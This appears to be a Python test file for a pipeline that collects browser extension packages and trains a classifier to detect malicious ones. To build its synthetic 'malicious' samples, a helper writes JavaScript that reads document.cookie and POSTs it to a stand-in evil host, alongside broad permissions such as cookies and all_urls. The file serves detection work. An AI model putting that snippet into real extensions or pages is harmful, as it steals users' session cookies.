"""Plumbing test for the collect -> evaluate -> model pipeline using SYNTHETIC packages.

These packages are invented to exercise the code. They say nothing about real-world accuracy.
"""
import io
import json
import os
import random
import sys
import tempfile
import unittest
import zipfile
from unittest import mock

sys.path.insert(0, os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "evaluation", "extensions"))
import collect
import evaluate
import extension_model as em
import extension_signals as xs


def make_pkg(rnd, malicious):
    perms = ["storage", "tabs"]
    hosts = ["https://api.site.com/*"]
    js = "chrome.storage.local.set({a:1});"
    if malicious:
        perms += rnd.sample(["cookies", "webRequest", "history", "clipboardRead"], rnd.randint(1, 3))
        hosts = ["<all_urls>"]
        js = f"const c=document.cookie;fetch('https://c{rnd.randint(1,99)}.evil{rnd.randint(1,9)}.top/x',{{method:'POST',body:c}});"
    elif rnd.random() < 0.3:
        perms.append("notifications")
    man = {"manifest_version": 3, "name": "t", "version": "1.0", "permissions": perms, "host_permissions": hosts}
    b = io.BytesIO()
    with zipfile.ZipFile(b, "w") as z:
        z.writestr("manifest.json", json.dumps(man))
        z.writestr("bg.js", js + " " * rnd.randint(0, 50))
    return b.getvalue()


class PipelineTest(unittest.TestCase):
    def test_collect_evaluate_and_model(self):
        rnd = random.Random(7)
        with tempfile.TemporaryDirectory() as tmp:
            crx = os.path.join(tmp, "crx")
            os.makedirs(crx)
            lines = ["id,label,note"]
            for i in range(30):
                for label in ("malicious", "benign"):
                    ext_id = "".join(rnd.choice("abcdefghijklmnop") for _ in range(32))
                    with open(os.path.join(crx, ext_id + ".zip"), "wb") as fh:
                        fh.write(make_pkg(rnd, label == "malicious"))
                    lines.append(f"{ext_id},{label},synthetic")
            ids_csv, out = os.path.join(tmp, "ids.csv"), os.path.join(tmp, "f.jsonl")
            with open(ids_csv, "w") as fh:
                fh.write("\n".join(lines))
            with mock.patch.object(sys, "argv", ["collect", ids_csv, out, "--crx-dir", crx, "--delay", "0"]):
                collect.main()
            with mock.patch.object(sys, "argv", ["collect", ids_csv, out, "--crx-dir", crx, "--delay", "0"]):
                collect.main()  # re-run is a no-op (resumable)
            recs = [json.loads(x) for x in open(out) if x.strip()]
            self.assertEqual(len(recs), 60)
            report = os.path.join(tmp, "r.txt")
            res = evaluate.main([out, "--report", report])
            self.assertGreater(res["auc"], 0.9)
            self.assertIn("Calibration", open(report).read())
            rows = [r["features"] for r in recs]
            labels = [1 if r["label"] == "malicious" else 0 for r in recs]
            model = em.train(rows, labels, xs.feature_names())
            p_bad = em.predict(model, rows[labels.index(1)])
            p_good = em.predict(model, rows[labels.index(0)])
            self.assertGreater(p_bad, p_good)
            path = os.path.join(tmp, "m.json")
            em.save(model, path)
            self.assertAlmostEqual(em.predict(em.load(path), rows[0]), em.predict(model, rows[0]))

    def test_failures_are_recorded_not_fatal(self):
        with tempfile.TemporaryDirectory() as tmp:
            ids_csv, out = os.path.join(tmp, "ids.csv"), os.path.join(tmp, "f.jsonl")
            with open(ids_csv, "w") as fh:
                fh.write("id,label\n" + "a" * 32 + ",benign\n")
            with mock.patch.object(collect.extension_fetch, "fetch_crx", side_effect=collect.extension_fetch.FetchError("gone")):
                with mock.patch.object(sys, "argv", ["collect", ids_csv, out, "--delay", "0"]):
                    collect.main()
            self.assertTrue(os.path.exists(out + ".failures.csv"))

    def test_auc_edge_cases(self):
        self.assertEqual(em.auc([0.1, 0.9], [0, 1]), 1.0)
        self.assertEqual(em.auc([0.9, 0.1], [0, 1]), 0.0)
        self.assertEqual(em.auc([0.5, 0.5], [0, 1]), 0.5)

    def test_model_absent_means_no_estimate(self):
        self.assertIsNone(em.load("/nonexistent/model.json"))


if __name__ == "__main__":
    unittest.main()
